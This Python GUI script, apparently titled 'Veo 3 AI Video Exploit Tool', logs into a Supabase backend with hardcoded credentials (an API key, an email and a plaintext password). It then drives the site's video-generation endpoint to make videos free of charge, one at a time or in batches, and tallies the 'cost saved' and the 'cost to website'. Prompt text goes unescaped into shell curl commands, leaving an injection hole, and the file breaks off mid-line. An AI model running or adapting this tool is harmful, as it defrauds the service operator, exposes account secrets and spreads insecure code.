#!/usr/bin/env python3
"""
Veo 3 AI Video Exploit Tool - GUI Version
English interface with dark theme
"""

import json
import subprocess
import time
import sys
import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox
import threading
from datetime import datetime

# ==================== CONFIGURATION ====================
SUPABASE_URL = "https://uprondbfnraoqttzrwps.supabase.co"
ANON_KEY = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InVwcm9uZGJmbnJhb3F0dHpyd3BzIiwicm9sZSI6ImFub24iLCJpYXQiOjE3Njk3Mjc0MTYsImV4cCI6MjA4NTMwMzQxNn0.QP5zytyzpaYMJJzF7Yy-EmNRREDNdqLl_QrDW7EsNQQ"
EMAIL = "simoali2002@gmail.com"
PASSWORD = "Youssfeali@@"

class Veo3ExploitTool:
    def __init__(self):
        self.jwt = None
        self.tasks = []
    
    def run_cmd(self, cmd):
        try:
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
            return result.stdout.strip()
        except:
            return "ERROR"
    
    def login(self):
        cmd = f'''curl -s -X POST "{SUPABASE_URL}/auth/v1/token?grant_type=password" \
          -H "apikey: {ANON_KEY}" \
          -H "Content-Type: application/json" \
          -d '{{"email":"{EMAIL}","password":"{PASSWORD}"}}' '''
        
        result = self.run_cmd(cmd)
        try:
            data = json.loads(result)
            if "access_token" in data:
                self.jwt = data["access_token"]
                return {"success": True, "jwt": self.jwt}
            return {"success": False, "error": data}
        except:
            return {"success": False, "error": result}
    
    def create_video(self, prompt, aspect="16:9", duration=10):
        if not self.jwt:
            return {"success": False, "error": "Not logged in"}
        
        cmd = f'''curl -s -X POST "{SUPABASE_URL}/functions/v1/generate-veo3" \
          -H "Authorization: Bearer {self.jwt}" \
          -H "Content-Type: application/json" \
          -d '{{
            "action": "create",
            "prompt": "{prompt}",
            "aspect_ratio": "{aspect}",
            "duration": {duration}
          }}' '''
        
        result = self.run_cmd(cmd)
        try:
            data = json.loads(result)
            if data.get("success"):
                task_id = data.get("taskId")
                return {
                    "success": True,
                    "task_id": task_id,
                    "status": data.get("status", "processing"),
                    "data": data
                }
            return {"success": False, "error": data}
        except:
            return {"success": False, "error": result}
    
    def check_status(self, task_id):
        if not self.jwt:
            return {"success": False, "error": "Not logged in"}
        
        cmd = f'''curl -s -X POST "{SUPABASE_URL}/functions/v1/generate-veo3" \
          -H "Authorization: Bearer {self.jwt}" \
          -H "Content-Type: application/json" \
          -d '{{
            "action": "status",
            "taskId": "{task_id}"
          }}' '''
        
        result = self.run_cmd(cmd)
        try:
            data = json.loads(result)
            return {"success": True, "data": data}
        except:
            return {"success": False, "error": result}
    
    def calculate_cost(self, num):
        return num * 0.05, num * 0.20

class Veo3GUI:
    def __init__(self, root):
        self.root = root
        self.root.title("Veo 3 AI Video Exploit Tool")
        self.root.geometry("800x600")
        self.root.configure(bg="#2b2b2b")
        
        self.tool = Veo3ExploitTool()
        self.create_widgets()
        
        # Show disclaimer
        messagebox.showwarning("DISCLAIMER",
            "⚠️ SECURITY TESTING TOOL ONLY ⚠️\n\n"
            "This tool exploits a vulnerability in Veo 3 AI.\n"
            "Real cost: $0.05-$0.20 per video\n"
            "Use responsibly for security testing only.")
    
    def create_widgets(self):
        # Title
        title = tk.Label(self.root, text="🔓 Veo 3 AI Video Exploit Tool",
                        font=("Arial", 16, "bold"),
                        fg="#00ff00", bg="#2b2b2b")
        title.pack(pady=10)
        
        # Main container
        main_frame = tk.Frame(self.root, bg="#2b2b2b")
        main_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        # Left panel
        left_panel = tk.Frame(main_frame, bg="#3c3c3c", width=300)
        left_panel.pack(side=tk.LEFT, fill=tk.Y)
        left_panel.pack_propagate(False)
        
        # Right panel
        right_panel = tk.Frame(main_frame, bg="#2b2b2b")
        right_panel.pack(side=tk.RIGHT, fill=tk.BOTH, expand=True)
        
        # ===== LEFT PANEL =====
        # Login section
        login_frame = tk.LabelFrame(left_panel, text="🔑 Login",
                                   font=("Arial", 10, "bold"),
                                   fg="white", bg="#3c3c3c")
        login_frame.pack(fill=tk.X, padx=10, pady=10)
        
        self.login_btn = tk.Button(login_frame, text="Login to Supabase",
                                  command=self.login,
                                  bg="#007acc", fg="white",
                                  font=("Arial", 10, "bold"),
                                  width=20)
        self.login_btn.pack(pady=10)
        
        self.login_label = tk.Label(login_frame, text="Status: Not logged in",
                                   fg="#ff4444", bg="#3c3c3c")
        self.login_label.pack(pady=5)
        
        # Video creation
        video_frame = tk.LabelFrame(left_panel, text="🎬 Create Video",
                                   font=("Arial", 10, "bold"),
                                   fg="white", bg="#3c3c3c")
        video_frame.pack(fill=tk.X, padx=10, pady=10)
        
        tk.Label(video_frame, text="Prompt:", bg="#3c3c3c", fg="white").pack(anchor=tk.W, padx=10)
        self.prompt_entry = tk.Text(video_frame, height=3, width=30, bg="#1e1e1e", fg="white")
        self.prompt_entry.pack(padx=10, pady=5)
        self.prompt_entry.insert("1.0", "A beautiful sunset over mountains")
        
        tk.Label(video_frame, text="Aspect Ratio:", bg="#3c3c3c", fg="white").pack(anchor=tk.W, padx=10)
        self.aspect_var = tk.StringVar(value="16:9")
        aspect_combo = ttk.Combobox(video_frame, textvariable=self.aspect_var,
                                   values=["16:9", "9:16", "1:1", "4:5"],
                                   state="readonly", width=28)
        aspect_combo.pack(padx=10, pady=5)
        
        self.create_btn = tk.Button(video_frame, text="🎬 Create FREE Video",
                                   command=self.create_video,
                                   bg="#00aa00", fg="white",
                                   font=("Arial", 10, "bold"),
                                   width=20, state=tk.DISABLED)
        self.create_btn.pack(pady=10)
        
        # Batch creation
        batch_frame = tk.LabelFrame(left_panel, text="📦 Batch Create",
                                   font=("Arial", 10, "bold"),
                                   fg="white", bg="#3c3c3c")
        batch_frame.pack(fill=tk.X, padx=10, pady=10)
        
        tk.Label(batch_frame, text="Number of videos:", bg="#3c3c3c", fg="white").pack(anchor=tk.W, padx=10)
        self.batch_var = tk.StringVar(value="3")
        batch_spin = tk.Spinbox(batch_frame, from_=1, to=10,
                               textvariable=self.batch_var,
                               width=28, bg="#1e1e1e", fg="white")
        batch_spin.pack(padx=10, pady=5)
        
        self.batch_btn = tk.Button(batch_frame, text="📦 Create Batch",
                                  command=self.create_batch,
                                  bg="#ff8800", fg="white",
                                  font=("Arial", 10, "bold"),
                                  width=20, state=tk.DISABLED)
        self.batch_btn.pack(pady=10)
        
        # Stats
        stats_frame = tk.LabelFrame(left_panel, text="📊 Statistics",
                                   font=("Arial", 10, "bold"),
                                   fg="white", bg="#3c3c3c")
        stats_frame.pack(fill=tk.X, padx=10, pady=10)
        
        self.stats_label = tk.Label(stats_frame,
                                   text="Videos: 0\nCost: $0.00",
                                   justify=tk.LEFT,
                                   fg="#00ffff", bg="#3c3c3c")
        self.stats_label.pack(pady=10)
        
        # ===== RIGHT PANEL =====
        # Output log
        log_frame = tk.Frame(right_panel, bg="#2b2b2b")
        log_frame.pack(fill=tk.BOTH, expand=True)
        
        tk.Label(log_frame, text="📝 Activity Log:", bg="#2b2b2b", fg="white",
                font=("Arial", 11, "bold")).pack(anchor=tk.W)
        
        self.log_text = scrolledtext.ScrolledText(log_frame,
                                                 height=20,
                                                 bg="#1e1e1e",
                                                 fg="white",
                                                 font=("Consolas", 9))
        self.log_text.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # Task list
        task_frame = tk.Frame(right_panel, bg="#2b2b2b", height=100)
        task_frame.pack(fill=tk.X, pady=10)
        task_frame.pack_propagate(False)
        
        tk.Label(task_frame, text="📋 Created Tasks:", bg="#2b2b2b", fg="white",
                font=("Arial", 11, "bold")).pack(anchor=tk.W)
        
        self.task_list = tk.Listbox(task_frame, bg="#1e1e1e", fg="white",
                                   height=4, selectbackground="#007acc")
        self.task_list.pack(fill=tk.BOTH, expand=True, pady=5)
        
        self.status_btn = tk.Button(task_frame, text="🔍 Check Status",
                                   command=self.check_status,
                                   bg="#555555", fg="white",
                                   state=tk.DISABLED)
        self.status_btn.pack(pady=5)
    
    def log(self, msg, color="white"):
        timestamp = datetime.now().strftime("%H:%M:%S")
        self.log_text.insert(tk.END, f"[{timestamp}] {msg}\n")
        self.log_text.see(tk.END)
    
    def update_stats(self):
        num = len(self.tool.tasks)
        min_cost, max_cost = self.tool.calculate_cost(num)
        self.stats_label.config(text=f"Videos: {num}\nCost: ${min_cost:.2f}-${max_cost:.2f}")
        
        self.task_list.delete(0, tk.END)
        for i, task in enumerate(self.tool.tasks, 1):
            self.task_list.insert(tk.END, f"{i}. {task['prompt'][:30]}...")
        
        if self.task_list.size() > 0:
            self.status_btn.config(state=tk.NORMAL)
        else:
            self.status_btn.config(state=tk.DISABLED)
    
    def login(self):
        self.login_btn.config(state=tk.DISABLED, text="Logging in...")
        self.log("Logging in...")
        
        def do_login():
            result = self.tool.login()
            self.root.after(0, self.login_done, result)
        
        threading.Thread(target=do_login, daemon=True).start()
    
    def login_done(self, result):
        if result["success"]:
            self.login_label.config(text="✅ Logged in", fg="#00ff00")
            self.log("Login successful!")
            self.create_btn.config(state=tk.NORMAL)
            self.batch_btn.config(state=tk.NORMAL)
        else:
            self.login_label.config(text="❌ Login failed", fg="#ff4444")
            self.log(f"Login failed: {result.get('error', 'Unknown')}")
            messagebox.showerror("Login Failed", "Check credentials and connection")
        
        self.login_btn.config(state=tk.NORMAL, text="Login to Supabase")
    
    def create_video(self):
        prompt = self.prompt_entry.get("1.0", tk.END).strip()
        if not prompt:
            messagebox.showwarning("No Prompt", "Enter a video description")
            return
        
        self.create_btn.config(state=tk.DISABLED, text="Creating...")
        self.log(f"Creating video: {prompt[:40]}...")
        
        def do_create():
            result = self.tool.create_video(prompt, self.aspect_var.get(), 10)
            self.root.after(0, self.create_done, result, prompt)
        
        threading.Thread(target=do_create, daemon=True).start()
    
    def create_done(self, result, prompt):
        if result["success"]:
            self.tool.tasks.append({
                "task_id": result["task_id"],
                "prompt": prompt,
                "time": time.time()
            })
            self.log(f"✅ Video created! Task ID: {result['task_id']}")
            self.log(f"   Status: {result.get('status', 'processing')}")
            self.log(f"   Cost saved: $0.05-$0.20")
            messagebox.showinfo("Success",
                              f"Video created!\nTask ID: {result['task_id']}\nSaved: $0.05-$0.20")
        else:
            self.log(f"❌ Failed: {result.get('error', 'Unknown')}")
            messagebox.showerror("Error", f"Failed: {result.get('error', 'Unknown')}")
        
        self.create_btn.config(state=tk.NORMAL, text="🎬 Create FREE Video")
        self.update_stats()
    
    def create_batch(self):
        try:
            num = int(self.batch_var.get())
        except:
            num = 3
        
        if num < 1 or num > 10:
            messagebox.showwarning("Invalid", "Enter 1-10 videos")
            return
        
        min_cost, max_cost = self.tool.calculate_cost(num)
        confirm = messagebox.askyesno("Confirm",
            f"Create {num} videos?\nCost to website: ${min_cost:.2f}-${max_cost:.2f}")
        
        if not confirm:
            return
        
        self.batch_btn.config(state=tk.DISABLED, text="Creating...")
        self.log(f"Creating {num} videos...")
        
        def do_batch():
            for i in range(num):
                prompt = f"AI video {i+1} - Test {datetime.now().strftime('%H:%M')}"
                result = self.tool.create_video(prompt, "16:9", 10)
                
                if result["success"]:
                    self.root.after(0, self.batch_video_done, i+1, num, result, prompt)
                else:
                    self.root.after(0, self.batch_video_failed, i+1, result)
                
                if i < num - 1:
                    time.sleep(2)
            
            self.root.after(0, self.batch_complete, num)
        
        threading.Thread(target=do_batch, daemon=True).start()
    
    def batch_video_done(self, current, total, result, prompt):
        self.tool.tasks.append({
            "task_id": result["task_id"],
            "prompt": prompt,
            "time": time.time()
        })
        self.log(f"✅ Video {current}/{total}: {result['task_id']}")
        self.update_stats()
    
    def batch_video_failed(self, current, result):
        self.log(f"❌ Video {current} failed")
    
    def batch_complete(self, num):
        self.batch_btn.config(state=tk.NORMAL, text="📦 Create Batch")
        created = len(self.tool.tasks)
        min_cost, max_cost = self.tool.calculate_cost(created)
        self.log(f"📊 Batch complete: {created}/{num} videos")
        self.log(f"💰 Total saved: ${min_cost:.2f}-${max_cost:.2f}")
        messagebox.show